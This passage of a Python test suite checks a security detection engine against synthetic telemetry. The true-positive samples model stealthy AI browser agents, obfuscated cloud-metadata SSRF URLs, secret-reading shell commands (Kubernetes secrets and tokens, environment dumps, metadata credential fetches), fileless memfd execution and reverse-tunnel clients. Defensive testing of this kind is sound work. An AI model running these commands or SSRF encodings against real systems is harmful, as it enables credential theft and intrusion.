            "timestamp": "2026-11-30T17:10:00Z",
            "surface": "web_portal",
            "source_host": "10.20.0.101",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/api/v1/inventory",
            "user_agent": "Mozilla/5.0 (X11; Linux)",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-30T17:10:05Z",
            "surface": "web_portal",
            "source_host": "10.20.0.101",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/api/v1/inventory",
            "user_agent": "Mozilla/5.0 (X11; Linux)",
            "status_code": 200,
        },
        {
            "timestamp": "2026-11-30T17:10:10Z",
            "surface": "web_portal",
            "source_host": "10.20.0.101",
            "dest_host": "portal.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/healthz",
            "user_agent": "Chrome/120",
            "status_code": 200,
        },
    ]
    tn_single_path.write_text("\n".join(json.dumps(e) for e in tn_single_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_single_path) == []


def test_stateful_flat_payload_causal_tls_loop_tp_and_hard_tns(tmp_path: Path) -> None:
    """Zero-IOC regression: stateful/prompt-cached LLM relays with flat bytes_out (no sawtooth climb).

    Covers OpenAI Responses API / server-side prompt caching / WebSocket Realtime relays where outbound
    payload sizes stay flat (~1.1KB-1.5KB) across turns, while rejecting fast microservice RPCs, fixed-size
    polling loops, concurrent workers active during inference, and low-diversity 2-target polling.
    """
    import json
    from datetime import datetime, timedelta, timezone

    def _iso(base: datetime, offset_s: float) -> str:
        return (base + timedelta(seconds=offset_s)).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z"

    base = datetime(2026, 12, 1, 1, 0, 0, tzinfo=timezone.utc)

    def _build_stream(
        *,
        host: str,
        relay: str,
        b_outs: list[int],
        b_ins: list[int],
        lats: list[float],
        gaps: list[float],
        targets: list[str],
        inject_inf_noise: bool = False,
    ) -> list[dict[str, object]]:
        events: list[dict[str, object]] = []
        t = 0.0
        for idx in range(len(b_outs)):
            lat = lats[idx]
            events.append(
                {
                    "timestamp": _iso(base, t),
                    "surface": "network",
                    "appliance": "pcap_tls_turn",
                    "source_host": host,
                    "dest_host": relay,
                    "dest_port": 443,
                    "event_type": "network",
                    "action": "tls_persistent_turn",
                    "bytes_out": b_outs[idx],
                    "bytes_in": b_ins[idx],
                    "raw_json": {
                        "stream_id": f"{host}:51200->{relay}:443",
                        "inference_latency_s": lat,
                        "out_duration_s": 0.05,
                        "in_duration_s": 0.15,
                        "client_turnaround_s": gaps[idx - 1] if idx > 0 else None,
                    },
                }
            )
            if inject_inf_noise:
                # Realistic continuous concurrent worker traffic firing during upstream latency and throughout gaps
                for sub_i, offset in enumerate((0.05 + lat * 0.5, 0.05 + lat + 6.0, 0.05 + lat + 12.0)):
                    events.append(
                        {
                            "timestamp": _iso(base, t + offset),
                            "surface": "web_portal",
                            "source_host": host,
                            "dest_host": f"svc-{idx}.internal",
                            "dest_port": 8080,
                            "event_type": "http",
                            "http_method": "GET",
                            "http_path": f"/internal/work/{idx}/{sub_i}",
                            "status_code": 200,
                        }
                    )
            i_end = t + 0.05 + lat + 0.15
            if idx < len(gaps):
                act_ts = i_end + 1.1
                events.append(
                    {
                        "timestamp": _iso(base, act_ts),
                        "surface": "web_portal",
                        "source_host": host,
                        "dest_host": targets[idx],
                        "dest_port": 443,
                        "event_type": "http",
                        "http_method": "GET",
                        "http_path": f"/api/v1/resource/{idx}",
                        "user_agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
                        "status_code": 200,
                    }
                )
                t = i_end + gaps[idx]
        return events

    # TP: Stateful/prompt-cached flat bytes_out + 18-42s jitter + 5 distinct targets -> CAUGHT via causal_tls_action_loop
    tp_path = tmp_path / "stateful_flat_causal_tp.jsonl"
    tp_events = _build_stream(
        host="10.44.0.15",
        relay="relay-stateful.example.net",
        b_outs=[1320, 1180, 1490, 1210, 1380, 1150],
        b_ins=[620, 790, 540, 880, 710, 660],
        lats=[1.1, 1.5, 1.3, 1.8, 1.2, 1.6],
        gaps=[18.0, 27.0, 35.0, 22.0, 41.0],
        targets=[
            "app-01.corp.local",
            "app-02.corp.local",
            "billing.corp.local",
            "identity.corp.local",
            "vault.corp.local",
        ],
    )
    tp_text = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    tp_path.write_text(tp_text, encoding="utf-8")
    assert not [tok for tok in FORBIDDEN_STATIC_IOC_TOKENS if tok in tp_text.lower()]

    tp_cands = scan_telemetry_file(tp_path)
    assert tp_cands, "Expected stateful/flat-payload causal TLS agent loop to be detected"
    reasons = {r for c in tp_cands for r in c.reasons}
    assert "causal_tls_action_loop" in reasons
    assert "llm_sawtooth_context_flow" not in reasons
    assert not (reasons & STATIC_DETECTION_REASONS)
    assert any("mode=stateful_flat" in d for c in tp_cands for d in c.matched_indicators)
    assert max(c.risk_score for c in tp_cands) >= 75

    # TN 1: Fast microservice RPC fanout (40-120ms latency) -> 0 FP
    tn_rpc_path = tmp_path / "benign_fast_rpc_tn.jsonl"
    tn_rpc_events = _build_stream(
        host="10.44.0.16",
        relay="grpc-gateway.corp.local",
        b_outs=[1320, 1180, 1490, 1210, 1380, 1150],
        b_ins=[620, 790, 540, 880, 710, 660],
        lats=[0.05, 0.08, 0.06, 0.11, 0.04, 0.09],
        gaps=[15.0, 20.0, 18.0, 22.0, 19.0],
        targets=["svc-a.local", "svc-b.local", "svc-c.local", "svc-d.local", "svc-e.local"],
    )
    tn_rpc_path.write_text("\n".join(json.dumps(e) for e in tn_rpc_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_rpc_path) == []

    # TN 2: Fixed-size polling/keepalive daemon (identical bytes_out & bytes_in) -> 0 FP
    tn_poll_path = tmp_path / "benign_fixed_size_poll_tn.jsonl"
    tn_poll_events = _build_stream(
        host="10.44.0.17",
        relay="upstream-slow.corp.local",
        b_outs=[1024, 1024, 1024, 1024, 1024, 1024],
        b_ins=[512, 512, 512, 512, 512, 512],
        lats=[1.2, 1.3, 1.1, 1.4, 1.2, 1.3],
        gaps=[20.0, 20.0, 20.0, 20.0, 20.0],
        targets=["svc-a.local", "svc-b.local", "svc-c.local", "svc-d.local", "svc-e.local"],
    )
    tn_poll_path.write_text("\n".join(json.dumps(e) for e in tn_poll_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_poll_path) == []

    # TN 3: Concurrent worker firing traffic during every slow upstream call -> 0 FP
    tn_busy_path = tmp_path / "benign_concurrent_worker_tn.jsonl"
    tn_busy_events = _build_stream(
        host="10.44.0.18",
        relay="upstream-slow.corp.local",
        b_outs=[1320, 1180, 1490, 1210, 1380, 1150],
        b_ins=[620, 790, 540, 880, 710, 660],
        lats=[1.4, 1.5, 1.3, 1.6, 1.4, 1.5],
        gaps=[18.0, 21.0, 19.0, 23.0, 20.0],
        targets=["svc-a.local", "svc-b.local", "svc-c.local", "svc-d.local", "svc-e.local"],
        inject_inf_noise=True,
    )
    tn_busy_path.write_text("\n".join(json.dumps(e) for e in tn_busy_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_busy_path) == []

    # TN 4: Low target diversity (only 2 distinct targets) -> 0 FP
    tn_two_path = tmp_path / "benign_two_target_sync_tn.jsonl"
    tn_two_events = _build_stream(
        host="10.44.0.19",
        relay="upstream-slow.corp.local",
        b_outs=[1320, 1180, 1490, 1210, 1380, 1150],
        b_ins=[620, 790, 540, 880, 710, 660],
        lats=[1.1, 1.4, 1.2, 1.5, 1.3, 1.2],
        gaps=[19.0, 24.0, 21.0, 25.0, 22.0],
        targets=["sync-a.local", "sync-b.local", "sync-a.local", "sync-b.local", "sync-a.local"],
    )
    tn_two_path.write_text("\n".join(json.dumps(e) for e in tn_two_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_two_path) == []


def test_real_chromium_playwright_stealth_evasion_beats_ja4_ua_but_caught_by_durable_pillars(
    tmp_path: Path,
) -> None:
    """Zero-IOC regression: literal Playwright/Chromium agent with authentic Chrome JA4, JA4H, and UA.

    Proves two critical architectural truths:
    1. TLS `JA4`, HTTP `JA4H`, and `User-Agent` detectors are 100% blind against genuine Chromium/Playwright
       (and must produce 0 FP on normal Chromium browsing).
    2. Durable, browser-agnostic pillars — stateless honey-route canaries, forced error-class calibration,
       write-then-readback verification, and post-perimeter endpoint/cloud signals — still catch the stealth
       Playwright agent at `alert` tier (`risk_score >= 80`) with zero static IOCs.
    """
    import json
    from datetime import datetime, timedelta, timezone

    base = datetime(2026, 12, 1, 9, 0, 0, tzinfo=timezone.utc)
    # Authentic Chrome 134 TLS JA4 (16 ciphers, 16 exts, h2), browser JA4H (9 headers, en-US), and clean UA
    real_chrome_ja4 = "t13d1616h2_8daaf6152771_e5627efa2ab1"
    real_chrome_ja4h = "ge11cr09enus_5e81b34521f1_000000000000_000000000000"
    real_chrome_ua = (
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/134.0.0.0 Safari/537.36"
    )
    canary_route = "/api/v1/internal/credential-export"

    # TP 1: Stealth Playwright agent using genuine Chromium + jittered 11-24s pacing, hitting forced error-class
    # calibration, API write-then-readback, and a passive honey-route canary -> CAUGHT without JA4/UA!
    pw_steps = [
        (0, "GET", "/docs/openapi.json", 200),
        (14, "GET", "/api/v1/projects", 200),
        (29, "POST", "/api/v1/projects", 415),
        (43, "DELETE", "/api/v1/projects/99", 405),
        (61, "GET", "/api/v1/nonexistent-endpoint-check", 404),
        (78, "PUT", "/api/v1/profile/settings", 200),
        (80, "GET", "/api/v1/profile/settings", 200),
        (96, "GET", canary_route, 403),
    ]
    tp_events = [
        {
            "timestamp": (base + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "web_portal",
            "source_host": "198.51.100.214",
            "dest_host": "app.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "user_agent": real_chrome_ua,
            "ja4": real_chrome_ja4,
            "ja4h": real_chrome_ja4h,
            "status_code": code,
        }
        for sec, method, path, code in pw_steps
    ]
    tp_path = tmp_path / "playwright_real_chromium_tp.jsonl"
    raw_tp = "\n".join(json.dumps(e) for e in tp_events) + "\n"
    assert not [tok for tok in FORBIDDEN_STATIC_IOC_TOKENS if tok in raw_tp.lower()]
    tp_path.write_text(raw_tp, encoding="utf-8")

    # Even WITHOUT canary_paths configured, behavioral web pillars still catch Playwright at alert tier
    cands_no_canary = scan_telemetry_file(tp_path)
    assert cands_no_canary, "Expected Playwright behavioral pillars to catch stealth Chromium without JA4/UA"
    reasons_no_canary = {r for c in cands_no_canary for r in c.reasons}
    assert not (reasons_no_canary & STATIC_DETECTION_REASONS)
    # Confirm JA4/UA detectors are honestly blind on authentic Chromium
    for ja4_ua_reason in (
        "browser_ua_stack_impersonation",
        "ja4_client_stack_whiplash",
        "ja4_proxy_collapse_multi_ua",
        "malformed_llm_browser_ua_cluster",
        "agentic_user_agent_burst",
    ):
        assert ja4_ua_reason not in reasons_no_canary
    assert {"spec_driven_api_targeting", "web_error_handling_calibration", "write_then_readback_verification"} <= reasons_no_canary
    assert any(c.alert_tier == "alert" and c.risk_score >= 80 for c in cands_no_canary)

    # WITH passive honey-route configured, Playwright trips deterministic canary_deception_tripwire (risk_score=100)
    cands_with_canary = scan_telemetry_file(tp_path, canary_paths=[canary_route])
    assert any(
        "canary_deception_tripwire" in c.reasons and c.risk_score == 100 and c.alert_tier == "alert"
        for c in cands_with_canary
    )

    # TN: Normal human browsing in authentic Chrome 134 (HTML + static CSS/JS/PNG assets, 1 stray 404) -> 0 FP
    benign_steps = [
        (0, "GET", "/dashboard", 200),
        (0.2, "GET", "/static/app.css", 200),
        (0.3, "GET", "/static/bundle.js", 200),
        (0.4, "GET", "/static/logo.png", 200),
        (0.5, "GET", "/favicon.ico", 404),
        (24, "GET", "/projects", 200),
        (24.2, "GET", "/static/projects.js", 200),
        (51, "GET", "/settings/profile", 200),
    ]
    tn_events = [
        {
            "timestamp": (base + timedelta(seconds=sec)).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "Z",
            "surface": "web_portal",
            "source_host": "198.51.100.215",
            "dest_host": "app.corp.local",
            "event_type": "http",
            "http_method": method,
            "http_path": path,
            "user_agent": real_chrome_ua,
            "ja4": real_chrome_ja4,
            "ja4h": real_chrome_ja4h,
            "status_code": code,
        }
        for sec, method, path, code in benign_steps
    ]
    tn_path = tmp_path / "benign_real_chromium_tn.jsonl"
    tn_path.write_text("\n".join(json.dumps(e) for e in tn_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_path, canary_paths=[canary_route]) == []


def test_obfuscated_imds_ssrf_decimal_hex_octal_ipv6(tmp_path: Path) -> None:
    """Catch Cairn-style decimal/hex/octal/IPv6 IMDS SSRF obfuscation on web & endpoint with 0 FP on normal IDs."""
    import json
    from datetime import datetime, timedelta, timezone

    base = datetime(2026, 12, 2, 12, 0, 0, tzinfo=timezone.utc)
    obfuscated_web_urls = [
        "/api/fetch?url=http://2852039166/latest/meta-data/",
        "/api/fetch?url=http://2852039170/v2/credentials",
        "/api/fetch?url=http://0xa9fea9fe/latest/meta-data/iam/",
        "/api/fetch?url=http://0xa9.0xfe.0xa9.0xfe/latest/meta-data/",
        "/api/fetch?url=http://0251.0376.0251.0376/latest/meta-data/",
        "/api/fetch?url=http://169.254.43518/latest/meta-data/",
        "/api/fetch?url=http://[::ffff:a9fe:a9fe]/latest/meta-data/",
        "/api/fetch?url=http://[fd00:ec2::254]/latest/meta-data/",
    ]
    for idx, uri in enumerate(obfuscated_web_urls):
        p = tmp_path / f"obf_imds_web_{idx}.jsonl"
        ev = {
            "timestamp": (base + timedelta(seconds=idx)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "web_portal",
            "source_host": f"198.51.100.{10 + idx}",
            "dest_host": "app.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": uri,
            "user_agent": "Mozilla/5.0",
            "status_code": 400,
        }
        p.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        cands = scan_telemetry_file(p)
        assert any("web_ssrf_or_upload_webshell" in c.reasons for c in cands), f"Missed obfuscated IMDS web SSRF: {uri}"

    # Endpoint command-line decimal/hex IMDS check
    ep_path = tmp_path / "obf_imds_ep.jsonl"
    ep_ev = {
        "timestamp": base.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "surface": "endpoint",
        "source_host": "web-01.corp.local",
        "actor": "www-data",
        "event_type": "process",
        "process": "/usr/bin/curl",
        "parent_process": "bash",
        "command_line": "curl -s http://0xa9fea9fe/latest/meta-data/iam/security-credentials/",
        "status_code": 0,
    }
    ep_path.write_text(json.dumps(ep_ev) + "\n", encoding="utf-8")
    ep_cands = scan_telemetry_file(ep_path)
    assert any("web_ssrf_or_upload_webshell" in c.reasons for c in ep_cands)

    # Negative control: normal Unix epoch timestamp and longer numeric order ID containing 2852039166 digits -> 0 FP
    tn_path = tmp_path / "obf_imds_tn.jsonl"
    tn_events = [
        {
            "timestamp": base.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "web_portal",
            "source_host": "198.51.100.99",
            "dest_host": "app.corp.local",
            "event_type": "http",
            "http_method": "GET",
            "http_path": "/api/v1/orders/928520391660?ts=1764710400",
            "user_agent": "Mozilla/5.0",
            "status_code": 200,
        }
    ]
    tn_path.write_text("\n".join(json.dumps(e) for e in tn_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(tn_path) == []


def test_distributed_idp_signup_burst_and_anchored_runtime_rce(tmp_path: Path) -> None:
    """Close Perplexity Cairn Sim 1 & Sim 3B gaps: distributed multi-IP signups + anchored node/java RCE."""
    import json
    from datetime import datetime, timedelta, timezone

    base = datetime(2026, 12, 3, 12, 0, 0, tzinfo=timezone.utc)

    # 1. TP: 15 disposable registrations across 10 rotated proxy IPs in ~30s -> caught by Pass 5b
    dist_events = [
        {
            "timestamp": (base + timedelta(seconds=i * 2)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "idp",
            "appliance": "okta",
            "source_host": f"198.51.100.{10 + (i % 10)}",
            "actor": f"trial_{i:02d}@throwaway.example",
            "dest_host": "sso.corp.local",
            "event_type": "user.lifecycle.create",
            "http_method": "POST",
            "http_path": "/api/v1/users/register",
            "status_code": 200,
        }
        for i in range(15)
    ]
    p_dist = tmp_path / "dist_idp_tp.jsonl"
    p_dist.write_text("\n".join(json.dumps(e) for e in dist_events) + "\n", encoding="utf-8")
    c_dist = scan_telemetry_file(p_dist)
    assert any(
        "idp_probe_registration_or_workflow_abuse" in c.reasons
        and "distributed_proxy_pool_probe" in c.reasons
        and c.risk_score >= 95
        for c in c_dist
    ), f"Expected distributed multi-IP signup burst alert, got: {c_dist}"

    # 1b. TN: Slow organic consumer signups (10 signups across 10 IPs over ~40 minutes = 0.25/min) -> 0 FP
    slow_events = [
        {
            "timestamp": (base + timedelta(seconds=i * 260)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "idp",
            "appliance": "okta",
            "source_host": f"198.51.100.{50 + i}",
            "actor": f"real_user_{i:02d}@customer.example",
            "dest_host": "sso.corp.local",
            "event_type": "user.lifecycle.create",
            "http_method": "POST",
            "http_path": "/api/v1/users/register",
            "status_code": 200,
        }
        for i in range(10)
    ]
    p_slow = tmp_path / "dist_idp_slow_tn.jsonl"
    p_slow.write_text("\n".join(json.dumps(e) for e in slow_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(p_slow) == []

    # 2. TP: Anchored node/java RCE (kubectl get secrets, /proc/self/environ, python3 -c, K8s SA token)
    for idx, (parent, child, cmd) in enumerate(
        [
            ("node", "/bin/bash", "bash -c 'kubectl get secrets --all-namespaces -o json'"),
            ("node", "/usr/bin/python3", "python3 -c 'import os; print(dict(os.environ))'"),
            ("java", "/bin/bash", "bash -c 'cat /proc/self/environ'"),
            ("java", "/bin/sh", "sh -c 'cat /var/run/secrets/kubernetes.io/serviceaccount/token'"),
        ]
    ):
        p_rt = tmp_path / f"runtime_rce_tp_{idx}.jsonl"
        ev = {
            "timestamp": base.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "endpoint",
            "source_host": "demo-api-01",
            "actor": "appuser",
            "event_type": "process",
            "process": child,
            "parent_process": parent,
            "command_line": cmd,
            "status_code": 0,
        }
        p_rt.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        c_rt = scan_telemetry_file(p_rt)
        assert any("web_parent_shell_spawn" in c.reasons for c in c_rt), f"Missed anchored runtime RCE: {parent}->{child} {cmd}"

    # 2b. TN: Benign node/java shells (npm build, Tanium Comply, JetBrains bash-integration) -> 0 FP
    for idx, (parent, child, cmd) in enumerate(
        [
            ("node", "/bin/sh", "sh -c 'npm run build --production'"),
            ("java", "/bin/bash", "/bin/bash /opt/Tanium/TaniumClient/extensions/comply/runtime_support/check.sh whoami"),
            ("java", "/bin/bash", "/bin/bash --rcfile /opt/jetbrains/plugins/terminal/bash-integration.bash -i"),
        ]
    ):
        p_btn = tmp_path / f"runtime_rce_tn_{idx}.jsonl"
        ev = {
            "timestamp": base.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "endpoint",
            "source_host": "dev-box-01",
            "actor": "devuser",
            "event_type": "process",
            "process": child,
            "parent_process": parent,
            "command_line": cmd,
            "status_code": 0,
        }
        p_btn.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        assert scan_telemetry_file(p_btn) == [], f"Unexpected FP on benign runtime shell: {cmd}"

    # 2c. Bypass resistance: appending benign Tanium/JetBrains substrings to RCE must STILL alert!
    for idx, (parent, child, cmd) in enumerate(
        [
            ("java", "/bin/bash", "bash -c 'kubectl get secrets -A; # bash-integration.bash'"),
            ("node", "/usr/bin/python3", "python3 -c 'import os; print(os.environ)' # TaniumClient/extensions/comply/runtime_support/"),
        ]
    ):
        p_byp = tmp_path / f"runtime_rce_bypass_{idx}.jsonl"
        ev = {
            "timestamp": base.strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "endpoint",
            "source_host": "demo-api-01",
            "actor": "appuser",
            "event_type": "process",
            "process": child,
            "parent_process": parent,
            "command_line": cmd,
            "status_code": 0,
        }
        p_byp.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        c_byp = scan_telemetry_file(p_byp)
        assert any("web_parent_shell_spawn" in c.reasons for c in c_byp), f"Exclusion bypass succeeded: {cmd}"

    # 1c. TN: Non-signup /api/v1/users/me/factors MFA enrollment burst across 10 IPs -> 0 FP
    mfa_events = [
        {
            "timestamp": (base + timedelta(seconds=i * 2)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "surface": "idp",
            "appliance": "okta",
            "source_host": f"198.51.100.{70 + i}",
            "actor": f"emp_{i:02d}@corp.local",
            "dest_host": "sso.corp.local",
            "event_type": "user.mfa.factor.activate",
            "http_method": "POST",
            "http_path": "/api/v1/users/me/factors",
            "status_code": 200,
        }
        for i in range(12)
    ]
    p_mfa = tmp_path / "dist_idp_mfa_tn.jsonl"
    p_mfa.write_text("\n".join(json.dumps(e) for e in mfa_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(p_mfa) == []

    # 1d. --scanner-ip CIDR allowlist honored by Pass 5b
    assert scan_telemetry_file(p_dist, authorized_scanner_ips=["198.51.100.0/24"]) == []


def test_linux_memfd_kworker_masquerade_and_frp_nps_tunnels(tmp_path: Path) -> None:
    """Regression: Linux fileless /memfd: execution, fake [kworker/...] execve masquerading,
    and FRP/NPS reverse-tunnel clients across engine + Linux/Windows Sigma rules, with anchored
    runc_cloned and benign admin/game-tool FP exclusions."""
    import json
    from datetime import datetime, timezone

    import yaml

    from artex_defense.eval_harness import evaluate_sigma_rule_on_events

    rules_dir = Path(__file__).resolve().parent.parent / "rules" / "sigma"
    lnx_rule = yaml.safe_load(
        (rules_dir / "artex_linux_staging_compiler_and_proxychains_pivot.yml").read_text(encoding="utf-8")
    )
    win_rule = yaml.safe_load(
        (rules_dir / "artex_post_exploit_ad_and_followon_c2.yml").read_text(encoding="utf-8")
    )
    base_ts = datetime(2026, 12, 3, 15, 0, 0, tzinfo=timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")

    # 1. Linux TPs: /memfd: payload, /memfd:runc_cloned_evil bypass attempt, [kworker/0:2] masquerade,
    #    renamed frpc.toml config, and renamed NPS (-server= + -vkey=)
    lnx_tps = [
        ("memfd_vshell", "/memfd:a (deleted)", "[kworker/0:2]", "linux_fileless_memfd_or_kworker_masquerade"),
        ("memfd_bypass", "/memfd:runc_cloned_evil", "/memfd:runc_cloned_evil -d", "linux_fileless_memfd_or_kworker_masquerade"),
        ("kworker_masq", "/usr/bin/systemd-helper", "[kworker/u16:1]", "linux_fileless_memfd_or_kworker_masquerade"),
        ("frp_renamed", "/tmp/svc_sync", "/tmp/svc_sync -c /tmp/frpc.toml", "socks_chisel_pivot_tunnel_mesh"),
        ("nps_renamed", "/dev/shm/worker", "/dev/shm/worker -server=198.51.100.20:8024 -vkey=abc123def", "socks_chisel_pivot_tunnel_mesh"),
        ("npc_bin", "/usr/local/bin/npc", "/usr/local/bin/npc -config=/tmp/c.conf", "socks_chisel_pivot_tunnel_mesh"),
    ]
    for name, proc, cmd, expected_reason in lnx_tps:
        ev = {
            "timestamp": base_ts,
            "surface": "endpoint",
            "source_host": "app-lnx-01",
            "actor": "www-data",
            "event_type": "process_create",
            "process": proc,
            "parent_process": "/bin/sh",
            "command_line": cmd,
            "status_code": 0,
        }
        p = tmp_path / f"{name}.jsonl"
        p.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        cands = scan_telemetry_file(p)
        assert any(expected_reason in c.reasons for c in cands), f"Missed {name}: {cands}"
        assert evaluate_sigma_rule_on_events(lnx_rule, [ev]) == 1, f"Linux Sigma missed {name}"

    # 2. Windows TPs: frpc.exe & renamed NPS flags
    for name, proc, cmd in [
        ("win_frpc", r"C:\ProgramData\net\frpc.exe", r"C:\ProgramData\net\frpc.exe -c C:\ProgramData\net\frpc.ini"),
        ("win_nps", r"C:\Users\Public\sync.exe", r"C:\Users\Public\sync.exe -server=198.51.100.20:8024 -vkey=deadbeef"),
    ]:
        ev = {
            "timestamp": base_ts,
            "surface": "endpoint",
            "source_host": "win-web-01",
            "actor": "iis_apppool",
            "event_type": "process_create",
            "process": proc,
            "parent_process": r"C:\Windows\System32\cmd.exe",
            "command_line": cmd,
            "status_code": 0,
        }
        p = tmp_path / f"{name}.jsonl"
        p.write_text(json.dumps(ev) + "\n", encoding="utf-8")
        cands = scan_telemetry_file(p)
        assert any("socks_chisel_pivot_tunnel_mesh" in c.reasons for c in cands), f"Missed {name}: {cands}"
        assert evaluate_sigma_rule_on_events(win_rule, [ev]) == 1, f"Windows Sigma missed {name}"

    # 3. Hard TNs (0 FP in both engine AND Sigma): Docker runc_cloned self-re-exec, ps grep kworker, benign "npc" string
    benign_events = [
        {
            "timestamp": base_ts,
            "surface": "endpoint",
            "source_host": "k8s-node-01",
            "actor": "root",
            "event_type": "process_create",
            "process": "/memfd:runc_cloned:/proc/self/exe (deleted)",
            "parent_process": "/usr/bin/containerd-shim-runc-v2",
            "command_line": "runc init",
            "status_code": 0,
        },
        {
            "timestamp": base_ts,
            "surface": "endpoint",
            "source_host": "k8s-node-01",
            "actor": "opsadmin",
            "event_type": "process_create",
            "process": "/usr/bin/grep",
            "parent_process": "/bin/bash",
            "command_line": "grep -F '[kworker/' /tmp/ps_snapshot.txt",
            "status_code": 0,
        },
        {
            "timestamp": base_ts,
            "surface": "endpoint",
            "source_host": "dev-ml-01",
            "actor": "dev",
            "event_type": "process_create",
            "process": "/usr/bin/python3",
            "parent_process": "/bin/bash",
            "command_line": "python3 train_npc_behavior.py --epochs 10",
            "status_code": 0,
        },
    ]
    p_tn = tmp_path / "memfd_frp_benign_tn.jsonl"
    p_tn.write_text("\n".join(json.dumps(e) for e in benign_events) + "\n", encoding="utf-8")
    assert scan_telemetry_file(p_tn) == []
    assert evaluate_sigma_rule_on_events(lnx_rule, benign_events) == 0
    assert evaluate_sigma_rule_on_events(win_rule, benign_events) == 0
